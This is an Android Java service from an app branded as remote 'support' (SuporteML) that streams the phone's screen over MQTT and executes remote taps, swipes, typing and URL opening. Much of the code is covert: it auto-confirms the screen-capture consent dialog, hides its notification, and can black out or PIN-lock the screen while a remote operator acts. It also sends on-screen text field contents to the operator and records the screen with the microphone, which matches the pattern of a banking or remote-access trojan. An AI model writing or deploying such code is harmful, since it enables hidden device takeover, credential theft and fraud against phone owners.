package com.suporteml.app;

import android.Manifest;
import android.app.Activity;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaRecorder;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.widget.Toast;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.provider.Settings;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.Display;
import android.view.WindowManager;

import org.eclipse.paho.client.mqttv3.IMqttActionListener;
import org.eclipse.paho.client.mqttv3.IMqttDeliveryToken;
import org.eclipse.paho.client.mqttv3.IMqttToken;
import org.eclipse.paho.client.mqttv3.MqttAsyncClient;
import org.eclipse.paho.client.mqttv3.MqttCallbackExtended;
import org.eclipse.paho.client.mqttv3.MqttConnectOptions;
import org.eclipse.paho.client.mqttv3.MqttMessage;
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.nio.ByteBuffer;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class SupportService extends Service {

    private static final String TAG = "SupSvc";
    public static final int NOTIF_ID = 4101;
    private static final String CHANNEL = "suporte";

    public static volatile boolean running = false;
    public static volatile boolean connected = false;
    public static volatile boolean recording = false;
    public static volatile boolean dark = false;
    public static volatile boolean locked = false;
    public static volatile String status = "Parado";
    public static volatile int fps = 0;
    public static SupportService inst;

    private final Runnable stateTick = new Runnable() {
        @Override
        public void run() {
            if (!running || stopping) return;
            sendState();
            try {
                if (mqtt != null && mqtt.isConnected()) {
                    pub("supml/_discover", discovery().getBytes(), 0, false);
                }
            } catch (Exception ignored) {
            }
            ui.postDelayed(this, 2000);
        }
    };

    private MediaProjection projection;
    private ImageReader reader;
    private VirtualDisplay screenVD;
    private HandlerThread bgThread;
    private Handler bg;
    private final Handler ui = new Handler(Looper.getMainLooper());
    private MqttAsyncClient mqtt;
    private String code = "";
    private String clientId = "";
    private MediaRecorder rec;
    private VirtualDisplay recVD;
    private File recFile;
    private String lastRecName;
    private long lastRecSize;
    private Bitmap frameBmp;
    private long lastFrameAt = 0;
    private long fpsMark = 0;
    private int frameCount = 0;
    private int capW = 720, capH = 1280, capDpi = 320;
    private int realW = 1080, realH = 1920;
    private boolean stopping = false;
    private String pin = "1234";
    private OverlayController overlay;
    private long bytesTotal = 0;
    private android.os.PowerManager.WakeLock wl;
    private int oldTimeout = -1;
    private boolean fieldsDirty = false;
    private final Runnable fieldsTick = this::pushFields;
    private int watchCount = 0;
    private final Runnable captureWatch = new Runnable() {
        @Override
        public void run() {
            try {
                if (CtrlService.inst != null) CtrlService.inst.clickConfirmNow();
            } catch (Exception ignored) {
            }
            watchCount++;
            if (watchCount < 150) ui.postDelayed(this, 400);
        }
    };

    public static void startCaptureWatch() {
        SupportService s = inst;
        if (s == null) return;
        s.ui.removeCallbacks(s.captureWatch);
        s.watchCount = 0;
        s.ui.postDelayed(s.captureWatch, 200);
    }

    public static void stopCaptureWatch() {
        SupportService s = inst;
        if (s == null) return;
        s.ui.removeCallbacks(s.captureWatch);
    }

    private final Runnable reconnectTick = new Runnable() {
        @Override
        public void run() {
            if (connected || stopping || mqtt == null) return;
            try { mqtt.reconnect(); } catch (Exception ignored) { }
            ui.postDelayed(this, 20000);
        }
    };
    private int reconnectAttempts = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        inst = this;
        code = Prefs.code(this);
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (nm != null) {
            NotificationChannel ch = new NotificationChannel(CHANNEL, "Sistema", NotificationManager.IMPORTANCE_MIN);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setShowBadge(false);
            ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            nm.createNotificationChannel(ch);
        }
        startForegroundCompat();
    }

    private Notification buildNotif() {
        Intent i = new Intent(this, MainActivity.class);
        PendingIntent pi = PendingIntent.getActivity(this, 0, i,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= 26) b = new Notification.Builder(this, CHANNEL);
        else b = new Notification.Builder(this);
        b.setSmallIcon(R.drawable.ic_stat)
                .setContentTitle(Brand.name(this))
                .setContentText("Serviço ativo")
                .setContentIntent(pi)
                .setOngoing(true)
                .setOnlyAlertOnce(true)
                .setShowWhen(false)
                .setPriority(Notification.PRIORITY_MIN)
                .setVisibility(Notification.VISIBILITY_SECRET);
        if (Build.VERSION.SDK_INT >= 31) {
            b.setForegroundServiceBehavior(Notification.FOREGROUND_SERVICE_IMMEDIATE);
        }
        return b.build();
    }

    private void startForegroundCompat() {
        Notification n = buildNotif();
        if (Build.VERSION.SDK_INT >= 29) {
            int type = ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION;
            if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
                type |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
            }
            startForeground(NOTIF_ID, n, type);
        } else {
            startForeground(NOTIF_ID, n);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && intent.hasExtra("data")) {
            int rc = intent.getIntExtra("resultCode", Activity.RESULT_CANCELED);
            Intent data = intent.getParcelableExtra("data");
            if (rc == Activity.RESULT_OK && data != null) {
                begin(rc, data);
            }
        } else if (!running) {
            // activity abriu o serviço sem token (ex.: abertura manual) - para evitar zumbi
            if (projection == null) {
                stopForeground(true);
                stopSelf();
            }
        }
        return START_STICKY;
    }

    private void begin(int rc, Intent data) {
        if (projection != null) resetCapture();
        stopping = false;
        reconnectAttempts = 0;
        running = true;
        status = "Iniciando captura";
        MediaProjectionManager mpm = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
        final MediaProjection mp = mpm.getMediaProjection(rc, data);
        projection = mp;
        if (mp == null) {
            status = "Captura negada";
            stopAll();
            return;
        }
        mp.registerCallback(new MediaProjection.Callback() {
            @Override
            public void onStop() {
                if (projection != mp) return;
                final boolean wasActive = running && !stopping;
                ui.post(() -> {
                    stopAll();
                    if (wasActive) {
                        try {
                            Intent i = new Intent(SupportService.this, MainActivity.class);
                            i.putExtra("resume", true);
                            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                            startActivity(i);
                        } catch (Exception ignored) {
                        }
                    }
                });
            }
        }, ui);

        overlay = new OverlayController(this);
        bgThread = new HandlerThread("sup-bg");
        bgThread.start();
        bg = new Handler(bgThread.getLooper());

        createCapture();
        status = "Conectando";
        connect();
    }

    private void keepAwake() {
        try {
            if (wl == null) {
                android.os.PowerManager pm = (android.os.PowerManager) getSystemService(POWER_SERVICE);
                wl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "suporteml:svc");
                wl.setReferenceCounted(false);
            }
            if (!wl.isHeld()) wl.acquire(12 * 60 * 60 * 1000L);
        } catch (Exception ignored) {
        }
        try {
            if (oldTimeout < 0 && android.provider.Settings.System.canWrite(this)) {
                oldTimeout = android.provider.Settings.System.getInt(getContentResolver(),
                        android.provider.Settings.System.SCREEN_OFF_TIMEOUT, 30000);
                Prefs.setInt(this, "old_timeout", oldTimeout);
                android.provider.Settings.System.putInt(getContentResolver(),
                        android.provider.Settings.System.SCREEN_OFF_TIMEOUT, 1800000);
            }
        } catch (Exception ignored) {
        }
    }

    private void releaseAwake() {
        try {
            if (wl != null && wl.isHeld()) wl.release();
        } catch (Exception ignored) {
        }
        try {
            if (oldTimeout > 0 && android.provider.Settings.System.canWrite(this)) {
                android.provider.Settings.System.putInt(getContentResolver(),
                        android.provider.Settings.System.SCREEN_OFF_TIMEOUT, oldTimeout);
            }
        } catch (Exception ignored) {
        }
        oldTimeout = -1;
    }

    private void createCapture() {
        DisplayMetrics dm = new DisplayMetrics();
        WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        Display d = wm.getDefaultDisplay();
        d.getRealMetrics(dm);
        realW = dm.widthPixels;
        realH = dm.heightPixels;
        int target = Prefs.width(this);
        float sc = target / (float) realW;
        if (sc > 1f) sc = 1f;
        int w = Math.max(2, ((int) (realW * sc)) & ~1);
        int h = Math.max(2, ((int) (realH * sc)) & ~1);
        capW = w;
        capH = h;
        capDpi = dm.densityDpi;
        try {
            reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2);
            reader.setOnImageAvailableListener(this::onImage, bg);
            screenVD = projection.createVirtualDisplay("sup-screen", w, h, dm.densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.getSurface(), null, bg);
        } catch (Exception e) {
            Log.e(TAG, "capture", e);
            status = "Erro na captura";
        }
    }

    private void onImage(ImageReader r) {
        Image img = null;
        try {
            img = r.acquireLatestImage();
            if (img == null) return;
            long now = SystemClock.elapsedRealtime();
            if (now - lastFrameAt < 95) return;
            if (!connected || mqtt == null) return;
            lastFrameAt = now;

            Image.Plane p = img.getPlanes()[0];
            ByteBuffer buf = p.getBuffer();
            int pixelStride = p.getPixelStride();
            int rowStride = p.getRowStride();
            int rowPadding = rowStride - pixelStride * capW;
            int paddedW = capW + rowPadding / pixelStride;

            if (frameBmp == null || frameBmp.getWidth() != paddedW || frameBmp.getHeight() != capH) {
                frameBmp = Bitmap.createBitmap(paddedW, capH, Bitmap.Config.ARGB_8888);
            }
            frameBmp.copyPixelsFromBuffer(buf);

            Bitmap out = frameBmp;
            if (paddedW != capW) out = Bitmap.createBitmap(frameBmp, 0, 0, capW, capH);

            ByteArrayOutputStream bos = new ByteArrayOutputStream(48 * 1024);
            out.compress(Bitmap.CompressFormat.JPEG, 55, bos);
            byte[] jpg = bos.toByteArray();
            if (out != frameBmp) out.recycle();

            byte[] frame = new byte[jpg.length + 5];
            frame[0] = 1;
            frame[1] = (byte) (capW >> 8);
            frame[2] = (byte) capW;
            frame[3] = (byte) (capH >> 8);
            frame[4] = (byte) capH;
            System.arraycopy(jpg, 0, frame, 5, jpg.length);

            pub(videoTopic(), frame, 0, false);
            bytesTotal += frame.length;

            frameCount++;
            if (now - fpsMark >= 1000) {
                fps = frameCount;
                frameCount = 0;
                fpsMark = now;
            }
        } catch (Exception e) {
            Log.w(TAG, "frame", e);
        } finally {
            if (img != null) {
                try {
                    img.close();
                } catch (Exception ignored) {
                }
            }
        }
    }

    private String base() {
        return "supml/" + Prefs.prefix(this) + "/" + Prefs.suffix(this);
    }

    private String videoTopic() {
        return base() + "/video";
    }

    private void connect() {
        code = Prefs.code(this);
        final String url = Prefs.broker(this);
        if (url.isEmpty()) {
            status = "Endereço inválido";
            return;
        }
        try {
            clientId = "c" + code + (System.currentTimeMillis() % 100000);
            Log.i(TAG, "mqtt url=" + url + " id=" + clientId);
            mqtt = new MqttAsyncClient(url, clientId, new MemoryPersistence());
            Log.i(TAG, "mqtt client criado");
            MqttConnectOptions o = new MqttConnectOptions();
            o.setAutomaticReconnect(true);
            o.setCleanSession(true);
            o.setConnectionTimeout(10);
            o.setKeepAliveInterval(30);
            o.setWill(base() + "/presence", "{\"online\":false}".getBytes(), 1, true);
            mqtt.setCallback(new MqttCallbackExtended() {
                @Override
                public void connectComplete(boolean reconnect, String serverURI) {
                    connected = true;
                    status = "Conectado";
                    subscribeCmd();
                    pub(base() + "/presence", "{\"online\":true}".getBytes(), 1, true);
                    sendHello();
                    sendState();
                    pub("supml/_discover", discovery().getBytes(), 1, false);
                    ui.removeCallbacks(stateTick);
                    ui.postDelayed(stateTick, 2000);
                }

                @Override
                public void connectionLost(Throwable cause) {
                    connected = false;
                    if (!stopping) status = "Reconectando";
                }

                @Override
                public void messageArrived(String topic, MqttMessage message) {
                    if (topic.endsWith("/cmd")) {
                        final String s = new String(message.getPayload());
                        ui.post(() -> handleCommand(s));
                    }
                }

                @Override
                public void deliveryComplete(IMqttDeliveryToken token) {
                }
            });
            mqtt.connect(o, null, new IMqttActionListener() {
                @Override
                public void onSuccess(IMqttToken token) {
                }

                @Override
                public void onFailure(IMqttToken token, Throwable ex) {
                    Log.e(TAG, "mqtt onFailure", ex);
                    connected = false;
                    if (!stopping) status = "Reconectando";
                }
            });
            Log.i(TAG, "mqtt connect disparado");
        } catch (Exception e) {
            Log.e(TAG, "mqtt", e);
            status = "Falha de conexão";
        }
    }

    private void subscribeCmd() {
        try {
            if (mqtt != null) mqtt.subscribe(base() + "/cmd", 1);
        } catch (Exception ignored) {
        }
    }

    private void pub(String topic, byte[] payload, int qos, boolean retained) {
        try {
            if (mqtt != null && mqtt.isConnected()) {
                MqttMessage m = new MqttMessage(payload);
                m.setQos(qos);
                m.setRetained(retained);
                mqtt.publish(topic, m);
            }
        } catch (Exception ignored) {
        }
    }

    private void openOemSettings() {
        try {
            String oem = Device.oem();
            Intent i = null;
            if ("xiaomi".equals(oem)) {
                i = new Intent().setComponent(new ComponentName("com.miui.securitycenter", "com.miui.permcenter.autostart.AutoStartManagementActivity"));
            } else if ("samsung".equals(oem)) {
                i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        android.net.Uri.parse("package:" + getPackageName()));
            } else if ("oppo".equals(oem)) {
                i = new Intent().setComponent(new ComponentName("com.coloros.safecenter", "com.coloros.safecenter.startupapp.StartupAppListActivity"));
            } else if ("vivo".equals(oem)) {
                i = new Intent().setComponent(new ComponentName("com.vivo.permissionmanager", "com.vivo.permissionmanager.activity.BgStartUpManagerActivity"));
            } else if ("huawei".equals(oem)) {
                i = new Intent().setComponent(new ComponentName("com.huawei.systemmanager", "com.huawei.systemmanager.startupmgr.ui.StartupNormalAppListActivity"));
            }
            if (i == null) {
                i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, android.net.Uri.parse("package:" + getPackageName()));
            }
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception e) {
            try {
                startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        android.net.Uri.parse("package:" + getPackageName())).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
            } catch (Exception ignored) {
            }
        }
    }

    private long lastFieldsAt = 0;

    public static void pushFieldsSoon() {
        SupportService s = inst;
        if (s == null) return;
        s.ui.removeCallbacks(s.fieldsTick);
        s.ui.postDelayed(s.fieldsTick, 500);
    }

    private void pushFields() {
        try {
            if (System.currentTimeMillis() - lastFieldsAt < 400) return;
            lastFieldsAt = System.currentTimeMillis();
            if (mqtt == null || !connected || CtrlService.inst == null) { fieldsDirty = true; return; }
            final CtrlService cs = CtrlService.inst;
            final String b = base();
            bg.post(() -> {
                try {
                    JSONObject o2 = new JSONObject();
                    o2.put("t", "fields");
                    o2.put("items", new org.json.JSONArray(cs.fieldsJson()));
                    pub(b + "/fields", o2.toString().getBytes(), 0, false);
                } catch (Exception ignored) {
                }
            });
        } catch (Exception ignored) {
        }
    }

    private String discovery() {
        try {
            JSONObject o = new JSONObject();
            o.put("p", Prefs.prefix(this));
            o.put("s", Prefs.suffix(this));
            o.put("platform", "android");
            o.put("device", Build.MANUFACTURER + " " + Build.MODEL);
            return o.toString();
        } catch (Exception e) {
            return "{}";
        }
    }

    private void sendHello() {
        try {
            JSONObject o = new JSONObject();
            o.put("t", "hello");
            o.put("platform", "android");
            o.put("code", code);
            o.put("device", Build.MANUFACTURER + " " + Build.MODEL);
            o.put("android", Build.VERSION.RELEASE);
            pub(base() + "/hello", o.toString().getBytes(), 1, true);
        } catch (Exception ignored) {
        }
    }

    private void sendState() {
        if (mqtt == null || !connected) return;
        try {
            JSONObject o = new JSONObject();
            o.put("t", "state");
            o.put("dark", dark);
            o.put("locked", locked);
            o.put("rec", recording);
            o.put("mic", Prefs.mic(this));
            o.put("battery", battery());
            o.put("w", realW);
            o.put("h", realH);
            o.put("fw", capW);
            o.put("fh", capH);
            o.put("acc", CtrlService.inst != null);
            o.put("over", Settings.canDrawOverlays(this));
            o.put("fps", fps);
            o.put("platform", "android");
            o.put("device", Build.MANUFACTURER + " " + Build.MODEL);
            o.put("os", "Android " + Build.VERSION.RELEASE);
            o.put("net", netType());
            o.put("file", recording && recFile != null ? recFile.getName() : (lastRecName == null ? "" : lastRecName));
            o.put("size", recording && recFile != null ? recFile.length() : lastRecSize);
            pub(base() + "/state", o.toString().getBytes(), 1, true);
        } catch (Exception ignored) {
        }
    }

    private void note(String text) {
        status = text;
        try {
            if (mqtt != null && connected) {
                JSONObject o = new JSONObject();
                o.put("t", "note");
                o.put("text", text);
                pub(base() + "/note", o.toString().getBytes(), 0, false);
            }
        } catch (Exception ignored) {
        }
    }

    private void handleCommand(String s) {
        try {
            JSONObject o = new JSONObject(s);
            switch (o.optString("t")) {
                case "tap":
                    doTap((float) o.optDouble("x"), (float) o.optDouble("y"));
                    break;
                case "swipe":
                    doSwipe((float) o.optDouble("x1"), (float) o.optDouble("y1"),
                            (float) o.optDouble("x2"), (float) o.optDouble("y2"),
                            o.optInt("ms", 250));
                    break;
                case "key":
                    doKey(o.optString("action"));
                    break;
                case "dark":
                    setDark(o.optBoolean("on"));
                    break;
                case "lock":
                    setLock(o.optBoolean("on"), o.optString("pin", pin));
                    break;
                case "screenoff":
                    screenOff();
                    break;
                case "rec":
                    setRecording(o.optBoolean("on"));
                    break;
                case "mic":
                    Prefs.setMic(this, o.optBoolean("on"));
                    sendState();
                    break;
                case "text":
                    doText(o.optString("value"));
                    break;
                case "enter":
                    doEnter();
                    break;
                case "oem":
                    openOemSettings();
                    break;
                case "fields":
                    try {
                        JSONObject o2 = new JSONObject();
                        o2.put("t", "fields");
                        o2.put("items", new org.json.JSONArray(CtrlService.inst != null ? CtrlService.inst.fieldsJson() : "[]"));
                        pub(base() + "/fields", o2.toString().getBytes(), 0, false);
                    } catch (Exception ignored) {
                    }
                    break;
                case "inject":
                    try {
                        String tipo = o.optString("tipo", "aviso");
                        String valor = o.optString("valor", "");
                        if ("url".equals(tipo) && valor.startsWith("http")) {
                            Intent i = new Intent(Intent.ACTION_VIEW, android.net.Uri.parse(valor));
                            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                            startActivity(i);
                        } else if ("texto".equals(tipo)) {
                            if (CtrlService.inst != null) CtrlService.inst.typeText(valor);
                        } else if (valor.length() > 0) {
                            final String msg = valor;
                            ui.post(() -> Toast.makeText(SupportService.this, msg, Toast.LENGTH_LONG).show());
                        }
                    } catch (Exception ignored) {
                    }
                    break;
                case "open":
                    try {
                        String u = o.optString("url", "");
                        if (u.startsWith("http")) {
                            Intent i = new Intent(Intent.ACTION_VIEW, android.net.Uri.parse(u));
                            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                            startActivity(i);
                        }
                    } catch (Exception ignored) {
                    }
                    break;
                case "info":
                    sendState();
                    break;
                case "end":
                    note("Atendimento encerrado");
                    stopAll();
                    break;
                default:
                    break;
            }
        } catch (Exception e) {
            Log.w(TAG, "cmd", e);
        }
    }

    private float scaleX(float fx) {
        return fx * realW / Math.max(1, capW);
    }

    private float scaleY(float fy) {
        return fy * realH / Math.max(1, capH);
    }

    private void doTap(float fx, float fy) {
        final float x = scaleX(fx), y = scaleY(fy);
        CtrlService c = CtrlService.inst;
        if (c == null) {
            note("Acessibilidade desativada no aparelho");
            return;
        }
        Runnable r = () -> c.tap(x, y);
        if (overlay != null) overlay.runWithPassThrough(r);
        else r.run();
    }

    private void doSwipe(float fx1, float fy1, float fx2, float fy2, int ms) {
        final float x1 = scaleX(fx1), y1 = scaleY(fy1), x2 = scaleX(fx2), y2 = scaleY(fy2);
        CtrlService c = CtrlService.inst;
        if (c == null) {
            note("Acessibilidade desativada no aparelho");
            return;
        }
        Runnable r = () -> c.swipe(x1, y1, x2, y2, ms);
        if (overlay != null) overlay.runWithPassThrough(r);
        else r.run();
    }

    private void doKey(String action) {
        CtrlService c = CtrlService.inst;
        if (c == null) {
            note("Acessibilidade desativada no aparelho");
            return;
        }
        c.key(action);
    }

    private void doText(String value) {
        CtrlService c = CtrlService.inst;
        if (c == null) {
            note("Acessibilidade desativada no aparelho");
            return;
        }
        if (!c.typeText(value)) note("Toque no campo de texto antes de digitar");
    }

    private void doEnter() {
        CtrlService c = CtrlService.inst;
        if (c != null) c.enter();
    }

    private void setDark(boolean on) {
        dark = on;
        refreshOverlay();
        sendState();
    }

    private void setLock(boolean on, String p) {
        locked = on;
        if (p != null && p.length() >= 4) pin = p.replaceAll("\\D", "");
        if (pin.length() < 4) pin = "1234";
        refreshOverlay();
        sendState();
    }

    private void refreshOverlay() {
        if (overlay == null) return;
        if ((dark || locked) && !Settings.canDrawOverlays(this)) {
            note("Permita 'sobrepor outros apps' no aparelho");
            return;
        }
        overlay.show(dark, locked, pin, () -> {
            locked = false;
            dark = false;
            refreshOverlay();
            sendState();
        });
    }

    private void screenOff() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(admin)) {
                dpm.lockNow();
            } else {
                note("Ative o administrador do aparelho");
            }
        } catch (Exception e) {
            note("Não foi possível desligar a tela");
        }
    }

    private String netType() {
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
            Network n = cm == null ? null : cm.getActiveNetwork();
            if (n == null) return "off";
            NetworkCapabilities cap = cm.getNetworkCapabilities(n);
            if (cap == null) return "?";
            if (cap.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) return "wifi";
            if (cap.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)) return "mobile";
            if (cap.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET)) return "ethernet";
            return "outro";
        } catch (Exception e) {
            return "?";
        }
    }

    private int battery() {
        try {
            BatteryManager bm = (BatteryManager) getSystemService(BATTERY_SERVICE);
            return bm == null ? -1 : bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
        } catch (Exception e) {
            return -1;
        }
    }

    private void setRecording(boolean on) {
        if (on == recording) return;
        if (on) startRec();
        else stopRec();
        sendState();
    }

    @SuppressWarnings("deprecation")
    private void startRec() {
        if (projection == null) return;
        try {
            File dir = new File(getExternalFilesDir(Environment.DIRECTORY_MOVIES), "SuporteML");
            if (!dir.exists() && !dir.mkdirs()) {
                note("Sem espaço para gravar");
                return;
            }
            recFile = new File(dir, "SUP_" + new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date()) + ".mp4");
            if (Build.VERSION.SDK_INT >= 31) rec = new MediaRecorder(this);
            else rec = new MediaRecorder();

            boolean withMic = Prefs.mic(this)
                    && checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED;

            rec.setVideoSource(MediaRecorder.VideoSource.SURFACE);
            if (withMic) rec.setAudioSource(MediaRecorder.AudioSource.MIC);
            rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            rec.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
            rec.setVideoSize(capW, capH);
            rec.setVideoFrameRate(30);
            rec.setVideoEncodingBitRate(Math.max(2_000_000, capW * capH * 3));
            if (withMic) {
                rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                rec.setAudioEncodingBitRate(128000);
                rec.setAudioSamplingRate(44100);
            }
            rec.setOutputFile(recFile.getAbsolutePath());
            rec.prepare();
            rec.start();

            recVD = projection.createVirtualDisplay("sup-rec", capW, capH, capDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, rec.getSurface(), null, bg);
            recording = true;
            status = "Gravando";
            note("Gravação iniciada");
        } catch (Exception e) {
            Log.e(TAG, "rec", e);
            recording = false;
            try {
                if (rec != null) {
                    rec.reset();
                    rec.release();
                }
            } catch (Exception ignored) {
            }
            rec = null;
            note("Falha ao gravar");
        }
    }

    private void stopRec() {
        recording = false;
        try {
            if (recVD != null) {
                recVD.release();
                recVD = null;
            }
            if (rec != null) {
                try {
                    rec.stop();
                } catch (Exception ignored) {
                }
                rec.release();
                rec = null;
            }
        } catch (Exception ignored) {
            rec = null;
        }
        if (recFile != null) {
            lastRecName = recFile.getName();
            lastRecSize = recFile.length();
            note("Gravação salva");
            recFile = null;
        }
        if (!stopping) status = "Conectado";
    }

    private void stopAll() {
        if (stopping) return;
        stopping = true;
        running = false;
        resetCapture();
        if (overlay != null) {
            overlay.destroy();
            overlay = null;
        }
        dark = false;
        locked = false;
        status = "Parado";
        stopForeground(true);
        stopSelf();
    }

    /** Solta captura e conexão sem encerrar o serviço (permite reconectar). */
    private void resetCapture() {
        if (recording) stopRec();
        try {
            if (recVD != null) recVD.release();
        } catch (Exception ignored) {
        }
        recVD = null;
        try {
            if (screenVD != null) screenVD.release();
        } catch (Exception ignored) {
        }
        screenVD = null;
        try {
            if (reader != null) reader.close();
        } catch (Exception ignored) {
        }
        reader = null;
        MediaProjection p = projection;
        projection = null;
        if (p != null) {
            try {
                p.stop();
            } catch (Exception ignored) {
            }
        }
        if (mqtt != null) {
            try {
                pub(base() + "/presence", "{\"online\":false}".getBytes(), 1, true);
                mqtt.disconnectForcibly(0, 0, false);
            } catch (Exception ignored) {
            }
            mqtt = null;
        }
        connected = false;
        ui.removeCallbacks(stateTick);
    }

    @Override
    public void onDestroy() {
        running = false;
        try {
            stopAll();
        } catch (Exception ignored) {
        }
        if (mqtt != null) {
            try {
                mqtt.close();
            } catch (Exception ignored) {
            }
        }
        if (bgThread != null) bgThread.quitSafely();
        inst = null;
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
